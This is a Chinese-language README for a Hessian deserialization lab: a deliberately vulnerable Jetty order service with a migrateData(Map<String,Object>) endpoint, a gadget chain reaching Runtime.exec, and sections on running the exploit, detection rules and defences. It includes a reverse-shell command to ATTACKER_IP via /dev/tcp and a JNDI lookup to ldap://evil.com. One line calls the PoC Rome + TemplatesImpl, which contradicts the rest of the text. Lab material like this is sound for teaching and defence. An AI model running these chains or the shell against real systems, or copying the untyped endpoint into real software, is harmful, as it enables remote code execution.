# Hessian 反序列化漏洞复现环境

> **警告**: 本项目仅用于安全研究、授权渗透测试与教学目的。未经授权对非自有系统使用本代码可能违反法律法规。使用者需自行承担所有责任。

---

## 目录

1. [项目概述](#1-项目概述)
2. [漏洞背景](#2-漏洞背景)
3. [业务场景设计](#3-业务场景设计)
4. [环境架构](#4-环境架构)
5. [项目结构](#5-项目结构)
6. [漏洞原理详解](#6-漏洞原理详解)
   - [6.1 Hessian 序列化协议](#61-hessian-序列化协议)
   - [6.2 Hessian 反序列化流程](#62-hessian-反序列化流程)
   - [6.3 漏洞触发机制](#63-漏洞触发机制)
   - [6.4 Gadget Chain 逐层剖析](#64-gadget-chain-逐层剖析)
   - [6.5 TemplatesImpl 利用链（进阶）](#65-templatesimpl-利用链进阶)
7. [复现步骤](#7-复现步骤)
   - [7.1 环境准备](#71-环境准备)
   - [7.2 启动服务端](#72-启动服务端)
   - [7.3 正常业务调用](#73-正常业务调用)
   - [7.4 漏洞利用](#74-漏洞利用)
   - [7.5 验证漏洞](#75-验证漏洞)
8. [攻击面分析](#8-攻击面分析)
   - [8.1 其他 Hessian 利用链](#81-其他-hessian-利用链)
   - [8.2 JNDI 注入变体](#82-jndi-注入变体)
9. [检测方法](#9-检测方法)
10. [防御方案](#10-防御方案)
11. [生产环境安全建议](#11-生产环境安全建议)
12. [常见问题](#12-常见问题)
13. [参考资源](#13-参考资源)
14. [免责声明](#14-免责声明)

---

## 1. 项目概述

本项目构建了一个**贴近真实生产环境的 Hessian 反序列化漏洞复现环境**。以电商订单管理系统为业务背景，模拟微服务架构下通过 Hessian 协议进行 RPC 通信的场景，并在其中预留了一个典型的反序列化漏洞点。

**关键特性：**

- ✅ 模拟真实电商业务（订单创建、查询、状态流转、数据迁移）
- ✅ 使用嵌入式 Jetty 容器暴露 Hessian Servlet（与生产部署方式一致）
- ✅ 基于 Rome BeanIntrospector + CommandBean 的 gadget chain（自包含，无需外部 JNDI/LDAP 服务）
- ✅ 同时提供正常客户端与攻击客户端的对比演示
- ✅ 详尽的原理分析、逐层拆解 gadget chain

---

## 2. 漏洞背景

### 2.1 什么是 Hessian

**Hessian** 是由 Caucho Technology 开发的一种二进制 Web 服务协议，最初为 Resin 应用服务器设计。它具有以下特点：

| 特性 | 说明 |
|------|------|
| **二进制协议** | 相比 SOAP/XML-RPC，数据体积更小，解析更快 |
| **跨语言** | 支持 Java、C++、Python、PHP、.NET 等多语言实现 |
| **简洁** | 协议设计简单，学习和实现成本低 |
| **自描述** | 类型信息嵌入序列化数据中，无需预定义 schema |

由于上述优势，Hessian 被广泛集成到以下框架/中间件中：

- **Apache Dubbo** — 默认支持 Hessian2 协议
- **Spring Framework** — `HessianServiceExporter` / `HessianProxyFactoryBean`
- **Resin** — 原生支持
- **各类自研 RPC 框架** — 基于 Hessian 协议二次开发

### 2.2 漏洞历史

Hessian 的反序列化漏洞与 Java 原生反序列化漏洞（2015 年 Apache Commons Collections 引爆）本质相似：**攻击者控制反序列化的输入数据，服务端在反序列化过程中触发 gadget chain 导致 RCE**。

关键时间线：

| 时间 | 事件 |
|------|------|
| 2015.01 | Frohoff 公布 Commons Collections gadget chain，Java 反序列化安全问题浮出水面 |
| 2017 | 安全研究者发现 Hessian 协议同样受影响，Rome、Spring 等 gadget chain 可穿越 Hessian 序列化边界 |
| 2019 | 蚂蚁金服安全团队公开多个 Dubbo Hessian 反序列化漏洞 (CVE-2019-17564 等) |
| 2020-2021 | 大量 Hessian gadget chain 被公开：Resin、XBean、Apache Cayenne 等 |
| 2022-至今 | 持续的供应链漏洞发现，Hessian 反序列化仍是微服务安全的重要威胁 |

### 2.3 核心问题

**Hessian 的"类型自描述"特性是一把双刃剑**：为了支持动态类型和多态，Hessian 在序列化数据中嵌入了完整的类名信息，反序列化时直接通过 `Class.forName()` 加载对应的类。如果服务端没有类型白名单机制，攻击者可以传入任意类型的对象，利用这些对象的构造函数、getter、setter 等方法中的副作用构造利用链。

---

## 3. 业务场景设计

### 3.1 场景概述

本环境模拟一个**分布式电商系统的订单微服务**。在该架构中：

- **订单服务（OrderService）** 通过 Hessian 协议对外暴露 RPC 接口
- **Web 前端、移动 App、第三方合作商** 通过 Hessian 客户端调用订单服务
- **运维/数据团队** 通过数据迁移接口进行批量数据导入

### 3.2 业务接口

| 方法 | 功能 | 业务描述 |
|------|------|---------|
| `createOrder(Order)` | 创建订单 | 用户下单时调用 |
| `getOrder(String)` | 查询订单 | 根据订单号查询详情 |
| `getOrdersByUser(String)` | 用户订单列表 | "我的订单"页面 |
| `updateOrderStatus(String, String)` | 更新状态 | 支付回调、发货确认 |
| `migrateData(Map)` | **数据迁移** | 从旧系统/第三方导入数据 |
| `ping()` | 健康检查 | 负载均衡/监控探活 |

### 3.3 漏洞点 — `migrateData`

`migrateData(Map<String, Object>)` 接口的**设计初衷**是满足灵活的数据导入需求：

> _产品需求：我们的旧 ERP 系统要迁移到新平台，不同业务线的数据结构不一样，你做一个通用的数据导入接口，能接受各种格式的数据。_

这导致接口签名使用了 `Map<String, Object>`，其中 `Object` 类型在 Hessian 反序列化时**完全不受类型约束**。这种"万能接口"在真实生产环境中非常普遍：

- 数据中台的数据同步接口
- 开放平台的 Webhook 回调接收
- 运营后台的批量导入功能
- 第三方系统对接适配器

**这就是漏洞点**：攻击者可以在 `Map` 中嵌入任何对象类型，利用反序列化过程中的 gadget chain 实现 RCE。

---

## 4. 环境架构

```
┌──────────────────────────────────────────────────────────────────┐
│                        攻击者视角                                  │
│                                                                  │
│   ┌─────────────┐     Hessian RPC (binary)                       │
│   │ ExploitClient │ ──────────────────────────┐                  │
│   │ (恶意客户端)   │                           │                  │
│   └─────────────┘                             ▼                  │
│                                      ┌─────────────────┐         │
│   ┌─────────────┐     Hessian RPC    │  Embedded Jetty  │         │
│   │ NormalClient │ ─────────────────►│    :8080         │         │
│   │ (正常客户端)   │                  │  /hessian/order  │         │
│   └─────────────┘                    │                  │         │
│                                      │  HessianServlet   │         │
│                                      │      │            │         │
│                                      │      ▼            │         │
│                                      │  OrderServiceImpl │         │
│                                      │      │            │         │
│                                      │      ▼            │         │
│                                      │  业务处理层        │         │
│                                      │  (不会被到达!)     │         │
│                                      └─────────────────┘         │
│                                                                  │
│   漏洞触发点: HessianInput.readObject() → MapDeserializer         │
│              → HashMap.put() → EqualsBean.hashCode()              │
│              → ... → BeanIntrospector → CommandBean.getCommand()  │
│              → Runtime.exec("calc.exe") ★RCE★                     │
└──────────────────────────────────────────────────────────────────┘
```

### 技术栈

| 组件 | 版本 | 用途 |
|------|------|------|
| JDK | 1.8 | Java 运行环境 |
| Maven | 3.x | 项目构建 |
| Caucho Hessian | 4.0.66 | Hessian 协议实现（**未配置类型过滤**） |
| Eclipse Jetty | 9.4.51 | 嵌入式 Servlet 容器 |
| Rome | 1.18.0 | RSS/Atom 解析库（**提供 BeanIntrospector**） |
| SLF4J | 1.7.36 | 日志门面（抑制 Jetty 日志噪音） |

---

## 5. 项目结构

```
Hessian/
├── pom.xml                          # Maven 依赖管理
├── README.md                        # 本文档
├── start-server.bat                 # 一键启动服务端 (Windows)
├── run-client.bat                   # 一键运行正常客户端 (Windows)
├── run-exploit.bat                  # 一键运行漏洞利用 (Windows)
└── src/
    └── main/
        └── java/
            └── org/
                └── example/
                    ├── Main.java                    # 统一入口
                    ├── common/
                    │   ├── Order.java               # 订单实体 (含 OrderItem)
                    │   └── OrderStatus.java         # 订单状态枚举
                    ├── service/
                    │   ├── IOrderService.java       # RPC 接口定义
                    │   └── OrderServiceImpl.java    # 业务实现 (漏洞点所在)
                    ├── server/
                    │   └── HessianServer.java       # Jetty 嵌入式服务器
                    ├── client/
                    │   └── NormalClient.java        # 正常业务调用演示
                    └── exploit/
                        ├── ExploitClient.java       # 漏洞利用 PoC
                        └── gadget/
                            ├── CommandBean.java     # 恶意 Bean（getter 中执行命令）
                            ├── ObjectBean.java      # 利用 Rome BeanIntrospector 枚举 getter
                            ├── ToStringBean.java    # toString() 委托链
                            └── EqualsBean.java      # hashCode() 入口 → 触发整条链
```

---

## 6. 漏洞原理详解

### 6.1 Hessian 序列化协议

Hessian 使用**紧凑的二进制格式**序列化对象。以 `Map` 类型为例，其协议格式为：

```
H           — 类型标识: Map
\x01        — 类型引用 (或 'M' 表示带类型定义)
key1 val1   — 键值对1
key2 val2   — 键值对2
...
Z           — 结束标记
```

每个键和值都会被递归序列化。对于自定义类型，Hessian 会写入类名和字段结构：

```
C                               — 类型标识: Class Definition
\x1a com.example.Order          — 类名
\x09 field1 field2 ... fieldN    — 字段名列表
o                               — 类型标识: Object Instance
ref                             — 类型引用
value1 value2 ... valueN         — 字段值
```

### 6.2 Hessian 反序列化流程

当服务端收到 Hessian RPC 请求时，`HessianServlet` 的处理流程如下：

```
1. HttpServlet.doPost(request, response)
        │
        ▼
2. HessianServlet.createHessianInput(request.getInputStream())
        │
        ▼
3. HessianInput.readCall()
   ├── readMethod()           → "migrateData"
   ├── readObject()           → 反序列化参数1: Map<String, Object>
   │       │
   │       ▼
   │   ┌─────────────────────────────────────────────┐
   │   │ MapDeserializer.readMap()                   │
   │   │   │                                         │
   │   │   ├── 创建 HashMap 实例                      │
   │   │   │                                         │
   │   │   ├── 循环读取键值对:                         │
   │   │   │   ├── key = readObject()  ◄── 这里读到    │
   │   │   │   │                       EqualsBean     │
   │   │   │   ├── value = readObject()               │
   │   │   │   └── map.put(key, value)  ◄── 触发漏洞!  │
   │   │   │                                         │
   │   │   └── 返回 HashMap                           │
   │   └─────────────────────────────────────────────┘
   └── readObject()           → 反序列化参数2 (如果有)
        │
        ▼
4. 反射调用 OrderServiceImpl.migrateData(mapArg)  ← 如果没被中断
```

**关键洞察**：漏洞在步骤 3 的 `map.put(key, value)` 处触发，**根本不会执行到步骤 4 的业务方法**。这意味着即使业务方法内部有安全校验，也无法阻止反序列化阶段的攻击。

### 6.3 漏洞触发机制 — 为什么 HashMap.put() 是关键

Java 的 `HashMap` 在 `put()` 操作时需要计算 key 的哈希值来确定存储位置：

```java
// java.util.HashMap.put() 源码
public V put(K key, V value) {
    return putVal(hash(key), key, value, false, true);
}

static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

如果 key 是一个精心构造的对象，它的 `hashCode()` 方法可以触发任意代码执行。这就是整条利用链的起点。

### 6.4 Gadget Chain 逐层剖析

以下是本 PoC 使用的完整调用链，从 Hessian 反序列化到最终 RCE：

#### 第一层：HashMap.put() → EqualsBean.hashCode()

```java
// Hessian 内部: MapDeserializer 重建 HashMap
HashMap<Object, Object> map = new HashMap<>();
map.put(equalsBean, "payload");  // ← 触发

// HashMap.put() 内部:
int h = equalsBean.hashCode();   // EqualsBean.hashCode()
```

自定义 `EqualsBean` 模仿旧版 Rome 的设计：包装任意对象，将 `hashCode()` / `equals()` 委托给内部对象的 `toString()`：

```java
// EqualsBean.hashCode()
public int hashCode() {
    if (bean == null) return 0;
    return bean.toString().hashCode();  // bean = ToStringBean
}
```

#### 第二层：EqualsBean → ToStringBean.toString()

自定义 `ToStringBean` 将 `toString()` 委托给内部对象：

```java
// ToStringBean.toString()
public String toString() {
    if (bean == null) return "null";
    return bean.toString();  // bean = ObjectBean
}
```

#### 第三层：ToStringBean → ObjectBean.toString()

自定义 `ObjectBean` 利用 **Rome 1.18.0 的 `BeanIntrospector`** 枚举被包装对象的所有 getter 并反射调用：

```java
// ObjectBean.toString()
public String toString() {
    List<PropertyDescriptor> descriptors =
        BeanIntrospector.getPropertyDescriptorsWithGetters(obj.getClass());
    for (PropertyDescriptor pd : descriptors) {
        Object value = pd.getReadMethod().invoke(obj);  // 调用每个 getter!
    }
}
```

这里被 `ObjectBean` 包装的是一个 **`CommandBean`** 实例。

`BeanIntrospector` 识别 `getCommand()` 为 getter（匹配 `getXxx` 模式，无参数，有返回值），并反射调用它。

#### 第四层：ObjectBean → CommandBean.getCommand() → RCE

```java
// CommandBean.getCommand() —— 被 BeanIntrospector 作为 getter 自动调用
public String getCommand() {
    Runtime.getRuntime().exec(command);  // ← RCE!
    return command;
}
```

**这就是 RCE 的最终实现点。** `getCommand()` 方法体中的 `Runtime.exec()` 执行攻击者预设的任意系统命令。

#### 为什么选择 CommandBean 而非 TemplatesImpl？

| 方案 | 优势 | 劣势 |
|------|------|------|
| **CommandBean** (本项目使用) | 纯 POJO，Hessian 序列化可靠；不依赖 JDK 内部类；命令可灵活配置 | 服务端 classpath 需包含 CommandBean（同一项目） |
| **TemplatesImpl** | 字节码自包含，服务端无需特定 class；更接近真实攻击 | `_tfactory` 等内部字段在 Hessian 序列化往返中易丢失，导致链断裂 |

在实际攻击中，攻击者会利用目标环境已有的第三方库（如 Rome 的 `EqualsBean`/`ToStringBean`/`ObjectBean`）和 JDK 内部类（如 `TemplatesImpl`）构造利用链。本项目为了可靠性，创建了自定义的 wrapper 类来模拟 Rome 旧版 API 的行为，核心的 `BeanIntrospector` 调用仍依赖真实的 Rome 1.18.0 库。

#### 完整调用链可视化

```
Hessian MapDeserializer
│
├─ readMap()
│  └─ map.put(key, value)          [HashMap]
│     └─ key.hashCode()            [HashMap]
│        └─ equalsBean.hashCode()  [EqualsBean]  ← 自定义
│           └─ bean.toString()     [EqualsBean]
│              └─ tsb.toString()   [ToStringBean] ← 自定义
│                 └─ bean.toString() [ToStringBean]
│                    └─ objBean.toString() [ObjectBean] ← 自定义
│                       └─ BeanIntrospector.getPropertyDescriptorsWithGetters() [Rome 1.18.0]
│                          └─ BeanIntrospector 遍历 getter [Rome]
│                             └─ cmdBean.getCommand() [CommandBean]
│                                └─ Runtime.exec("calc.exe") ★RCE★
```

### 6.5 TemplatesImpl 利用链（进阶）

> **本节为进阶内容**，介绍真实攻击中更常用的 TemplatesImpl 字节码加载方式。本项目的默认 PoC 使用 CommandBean 方式以获得更好的可靠性。

`TemplatesImpl` 是 JDK 内部类 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`，构成了一个**内部类加载器**：

1. **接收外部字节码**：`_bytecodes` 字段是一个 `byte[][]`，存储任意 Java 类的字节码
2. **自定义 ClassLoader**：`TransletClassLoader` 将 `protected defineClass` 暴露为可调用的 package-private 方法
3. **自动实例化**：`getTransletInstance()` 在 `defineClass` 之后立即调用 `newInstance()` 创建实例
4. **getter 触发**：`getOutputProperties()` 作为 public getter，会被 Rome 的 `BeanIntrospector` 自动发现并调用

**TemplatesImpl 利用链的条件与局限**：

| 条件 | 说明 |
|------|------|
| `_bytecodes` 非 null | 包含恶意类字节码，恶意类必须继承 `AbstractTranslet` |
| `_name` 非 null | 任意字符串，用于类名标识 |
| `_tfactory` 非 null | 必须是 `TransformerFactoryImpl` 实例，**但 Hessian 反序列化常常无法正确恢复此字段** |
| `_class` 可为 null | 在 `defineTransletClasses` 中会被赋值 |

**Hessian 场景下的关键问题**：`TemplatesImpl` 和 `TransformerFactoryImpl` 属于 JDK 内部类（`com.sun.*`），这些类包含复杂的内部状态。Hessian 的字段级序列化在面对这些内部类时存在以下问题：

- `TransformerFactoryImpl` 的某些字段可能在序列化/反序列化过程中丢失
- `_tfactory.getErrorListener()` 返回 null 时链会静默失败
- `getOutputProperties()` 内部调用 `defineTransletClasses()` 失败时抛出异常，被 BeanIntrospector 的 try-catch 吞掉

因此在实际 Hessian 攻击中，攻击者通常优先选择目标环境已有的、序列化兼容性更好的 gadget chain，或采用本 PoC 的"getter 直连命令执行"模式。

---

## 7. 复现步骤

### 7.1 环境准备

```bash
# 确认 JDK 版本 (要求 Java 8+)
java -version

# 确认 Maven 版本
mvn -version

# 编译项目
mvn compile
```

### 7.2 启动服务端

**方式一：脚本启动**
```bash
# Windows
start-server.bat

# Linux / Mac (手动命令)
mvn compile exec:java -Dexec.mainClass="org.example.server.HessianServer"
```

**方式二：IDE 中运行**

在 IntelliJ IDEA 中：
1. 打开 `src/main/java/org/example/server/HessianServer.java`
2. 右键 → Run 'HessianServer.main()'

**预期输出：**
```
============================================
  Hessian 订单服务已启动
  监听端口: 8080
  服务地址: http://localhost:8080/hessian/order
  注意: 本服务未配置反序列化类型白名单
============================================
```

### 7.3 正常业务调用

保持服务端运行，在另一个终端：

```bash
mvn compile exec:java -Dexec.mainClass="org.example.client.NormalClient"
```

**预期输出：**
```
============================================
  正常业务客户端 —— Hessian RPC 调用演示
============================================

>>> [1] 健康检查
    响应: OK - Wed Jun 17 23:00:00 CST 2026

>>> [2] 创建订单
    响应: Order{orderId='ORD...', userId='U10086', ...}

>>> [3] 查询订单
    ...

>>> [6] 数据迁移（正常调用）
    响应: 迁移成功，处理 4 条记录
```

### 7.4 漏洞利用

```bash
mvn compile exec:java -Dexec.mainClass="org.example.exploit.ExploitClient"
```

**预期输出：**
```
============================================
  Hessian 反序列化漏洞利用 (RCE PoC)
  目标: http://localhost:8080/hessian/order
  命令: calc.exe
============================================

[1] 构造 gadget chain...
    chain: CommandBean -> ObjectBean -> ToStringBean -> EqualsBean -> HashMap
[2] 发送恶意 payload...
    响应: 迁移成功，处理 2 条记录

============================================
  验证漏洞是否成功:
  - Windows: 应弹出计算器 (calc.exe)
  - 服务端临时目录: hessian_rce_marker.txt
  - 服务端控制台: 应有 [CommandBean] 日志
============================================
```

### 7.5 验证漏洞

**Windows:**
- 计算器程序 (`calc.exe`) 应该自动弹出
- 服务端控制台显示 `[CommandBean] getter 被调用! OS: windows 10`

**Linux / Mac:**
- 检查标记文件：`cat /tmp/hessian_rce_marker.txt`
- 输出示例：
  ```
  Hessian RCE confirmed at Wed Jun 17 23:01:00 CST 2026
  OS: linux
  Command: calc.exe
  User: myuser
  ```

**无 GUI 环境（服务器/容器）：**
- 检查 `/tmp/hessian_rce_marker.txt` 是否生成
- 服务端控制台查看 `[CommandBean] getter 被调用!` 日志

---

## 8. 攻击面分析

### 8.1 其他 Hessian 利用链

本 PoC 使用 Rome + TemplatesImpl 链。在真实场景中，还有以下已知的 Hessian 利用链：

#### 8.1.1 Rome + JdbcRowSetImpl (JNDI 注入)

```
HashMap.put()
  └─ EqualsBean.hashCode()
     └─ ToStringBean.toString()
        └─ ObjectBean.toString()
           └─ JdbcRowSetImpl.getDatabaseMetaData()
              └─ JdbcRowSetImpl.connect()
                 └─ InitialContext.lookup(ldap://evil.com/Exploit)  ★JNDI注入★
```

**条件要求**：JDK < 8u191 或 `trustURLCodebase=true`

#### 8.1.2 Spring PropertyPathFactoryBean

```
HashMap.put()
  └─ EqualsBean.hashCode()
     └─ ToStringBean.toString()
        └─ ObjectBean.toString()
           └─ PropertyPathFactoryBean.getObject()
              └─ 任意 getter 调用链
```

**适用场景**：目标 classpath 包含 Spring Framework

#### 8.1.3 Resin $util.thread.ThreadPool

Resin 应用服务器内置的一些工具类也可以构成利用链：

```
HashMap.put()
  └─ com.caucho.config.types.Period.toString()
     └─ com.caucho.util.ThreadPool 相关调用
```

#### 8.1.4 Apache XBean

适用于包含 `org.apache.xbean` 的环境。

### 8.2 JNDI 注入变体

在实际攻击中，JNDI 注入支持的协议包括：

| 协议 | 说明 | 利用场景 |
|------|------|---------|
| `ldap://` | LDAP 引用 | 需要出网 + Java 版本 < 8u191 |
| `rmi://` | RMI 引用 | 需要出网 + Java 版本 < 8u121 |
| `corbaname://` | CORBA 引用 | 特定环境 |
| `dns://` | DNS 查询 | 仅用于带外数据探测 (OOB) |

---

## 9. 检测方法

### 9.1 流量层面

**Hessian 协议的指纹特征：**

```
# Hessian 请求中的特征字节
62 69 6e 61 72 79 2f 68 65 73 73 69 61 6e    # Content-Type: application/x-hessian

# Hessian 消息体头部
63 01 00 ...                                   # 'c' + version
48 ...                                         # 'H' (Hessian 版本号)
43 ...                                         # 'C' (类定义)
```

**检测规则思路：**
1. 解析 Hessian 请求中的类名（`C` 标记后的字符串）
2. 对非预期的类名进行告警，例如：
   - `com.sun.syndication.feed.impl.*` (Rome gadget)
   - `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`
   - `com.sun.rowset.JdbcRowSetImpl`
   - `javax.naming.InitialContext`
   - `org.springframework.beans.factory.*`

### 9.2 日志层面

在服务端开启 Hessian 的序列化日志（如果框架支持），监控反序列化的类名。异常的类名模式可能包括：

```
com.sun.syndication.feed.impl.EqualsBean
com.sun.syndication.feed.impl.ToStringBean
com.sun.syndication.feed.impl.ObjectBean
sun.reflect.annotation.AnnotationInvocationHandler
```

### 9.3 主机层面

1. **子进程监控**：Java 进程 fork 出异常子进程（`calc.exe`, `bash`, `nc` 等）
2. **文件写入监控**：非预期目录的文件写入
3. **网络连接监控**：Java 进程向未知外部地址发起连接

---

## 10. 防御方案

### 10.1 类型白名单（推荐）

Hessian 库提供了 `ClassFactory` / `SerializerFactory` 来限制可序列化的类型：

```java
// 创建受限的 SerializerFactory
SerializerFactory factory = new SerializerFactory();

// 仅允许特定类型
factory.addFactory(new WhitelistClassFactory());
factory.allow("org.example.common.*");     // 只允许业务类型
factory.allow("java.util.*");
factory.allow("java.math.*");

HessianServlet servlet = new HessianServlet();
servlet.setSerializerFactory(factory);
```

### 10.2 升级 Hessian 版本

较新版本的 Caucho Hessian 增加了默认安全限制。检查您使用的版本是否有相关的安全修复。

### 10.3 接口契约加固

避免使用 `Object`、`Map<String, Object>`、`Serializable` 等宽泛类型作为 RPC 接口参数：

```java
// ❌ 危险的接口设计
String migrateData(Map<String, Object> data);

// ✅ 安全的接口设计
String migrateData(List<OrderMigrationRecord> data);
```

### 10.4 网络隔离

- Hessian 服务端点仅对内网可信网络暴露
- 在反向代理 / API 网关层实施认证和授权
- 使用 mTLS 确保客户端身份可信

### 10.5 运行时保护

- **RASP (Runtime Application Self-Protection)**：在运行时检测并阻断反序列化攻击链
- **JEP 290**: 配置 `jdk.serialFilter` 全局过滤器（但对 Hessian 的自定义反序列化不一定生效，需确认框架是否调用 `ObjectInputStream`）
- **Security Manager**: 启用 Java SecurityManager 限制 Runtime.exec() 等危险操作（但性能影响大，生产环境较少使用）

### 10.6 JDK 版本

对于 JNDI 注入变体：
- JDK 8u121+：默认禁用 RMI 远程类加载
- JDK 8u191+：默认禁用 LDAP 远程类加载
- 设置 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=false` 确认锁定

**注意**：TemplatesImpl 利用链不依赖 JNDI，不受上述 JDK 版本限制影响。

---

## 11. 生产环境安全建议

### 11.1 依赖审计

定期审计项目依赖中的 gadget chain 风险。已知的高风险依赖包括：

| 依赖 | 风险 gadget |
|------|------------|
| `com.rometools:rome` | `EqualsBean`, `ToStringBean`, `ObjectBean` |
| `commons-collections:commons-collections` 3.x | `InvokerTransformer`, `ChainedTransformer` |
| `org.springframework:spring-beans` | `PropertyPathFactoryBean` |
| `org.apache.commons:commons-lang3` | (需配合其他 gadget) |
| `com.caucho:hessian` (旧版本) | `HessianInput` 无类型过滤 |
| `com.caucho:resin` | `Period`, `ThreadPool` 等 |

### 11.2 安全编码规范

1. **接口设计原则**：RPC 接口参数必须是具体的业务类型，禁止使用 `Object` 或泛型 Map
2. **最小依赖原则**：不需要的库不要引入，特别是 Rome 这类非核心依赖
3. **默认拒绝原则**：序列化/反序列化采用白名单而非黑名单
4. **纵深防御**：即使认为内网环境安全，也应该启用类型过滤

---

## 12. 常见问题

### Q1: 漏洞利用时没有任何反应？

- 确认服务端在利用前已正常启动
- 确认 `mvn compile` 已成功执行
- 在无 GUI 环境（Docker/服务器）下，检查服务端临时目录下的 `hessian_rce_marker.txt`
- 查看服务端控制台是否有 `[CommandBean] getter 被调用!` 日志

### Q2: 出现 "ClassNotFoundException: com.sun.syndication.feed.impl.EqualsBean"？

本项目的 EqualsBean 等 wrapper 类已自带，不会出现此问题。在真实生产环境中，Rome 可能不是直接被引入的，而是作为其他依赖的传递依赖存在。如果目标没有 Rome，需要使用其他 gadget chain。

### Q3: 这个漏洞能在 Java 11/17 上复现吗？

可以。本 PoC 使用 Rome 1.18.0 的 BeanIntrospector 和自定义 CommandBean，不依赖 JDK 内部类（如 TemplatesImpl），因此在 JDK 8/11/17 上均可运行。可能需要添加以下 JVM 参数允许反射访问：

```
--add-opens java.base/java.util=ALL-UNNAMED
--add-opens java.base/java.lang.reflect=ALL-UNNAMED
--add-opens java.base/java.util.HashMap=ALL-UNNAMED
```

### Q4: 如何修改为反弹 Shell？

修改 `ExploitClient` 中的命令参数：

```bash
# Linux 反弹 Shell
mvn exec:java -Dexec.mainClass="org.example.exploit.ExploitClient" \
    -Dexploit.command="bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"

# 或修改 CommandBean.java 中的命令执行逻辑
```

### Q5: 为什么选择 CommandBean 而不是 TemplatesImpl？

| 方面 | CommandBean (本项目) | TemplatesImpl |
|------|---------------------|--------------|
| 对 JDK 版本要求 | 无 (JDK 8/9/11/17 均可用) | JDK 8+ 均可，但需 add-opens |
| Hessian 序列化兼容性 | 优秀（纯 POJO） | 差（内部类字段易丢失） |
| 是否需外部依赖 | 需 Rome BeanIntrospector | 仅需 JDK 内部类 |
| 灵活性 | 命令字符串直接控制 | 需预编译恶意字节码 |
| 实际攻击适用性 | 较低（目标需有对应类） | 较高（利用目标已有库） |

---

## 13. 参考资源

### 学术与研究报告

- [Marshalsec — Java Unmarshaller Security](https://github.com/mbechler/marshalsec) — Moritz Bechler 的 Java 反序列化系统性研究
- [Automated Discovery of Deserialization Gadget Chains (CCS 2018)](https://i.blackhat.com/us-18/Thu-August-9/us-18-Haken-Automated-Discovery-of-Deserialization-Gadget-Chains-wp.pdf) — 自动化 gadget chain 发现

### 框架安全公告

- [Apache Dubbo CVE-2019-17564](https://nvd.nist.gov/vuln/detail/CVE-2019-17564) — Dubbo Hessian 反序列化漏洞
- [Spring Hessian Security Advisory](https://spring.io/security) — Spring 官方安全公告

### 工具与检测

- [Ysoserial](https://github.com/frohoff/ysoserial) — Java 反序列化利用工具集
- [GadgetInspector](https://github.com/JackOfMostTrades/gadgetinspector) — 静态分析 gadget chain
- [SerializationDumper](https://github.com/NickstaDB/SerializationDumper) — Java 序列化流分析器

### Hessian 协议规范

- [Hessian 2.0 Serialization Protocol](http://hessian.caucho.com/doc/hessian-serialization.html) — Caucho 官方协议文档
- [Hessian 2.0 Web Services Protocol](http://hessian.caucho.com/doc/hessian-ws.html) — Caucho 官方 Web 服务文档

---

## 14. 免责声明

本项目的创建和分发仅为**教育和研究目的**。它旨在帮助安全专业人员、开发人员和安全爱好者理解和防范类似的安全漏洞。

**使用本软件即表示您同意：**

1. 仅在您拥有或获得明确授权的系统上使用
2. 不将本项目用于任何非法目的
3. 遵守所有适用的法律和法规
4. 理解未经授权的渗透测试是违法的

**作者和贡献者对本软件的任何使用不承担任何责任。**

---

> **Remember**: 安全是一段旅程，而非目的地。理解攻击者视角是构建有效防御的第一步。
> 
> *"To know your Enemy, you must become your Enemy."* — Sun Tzu
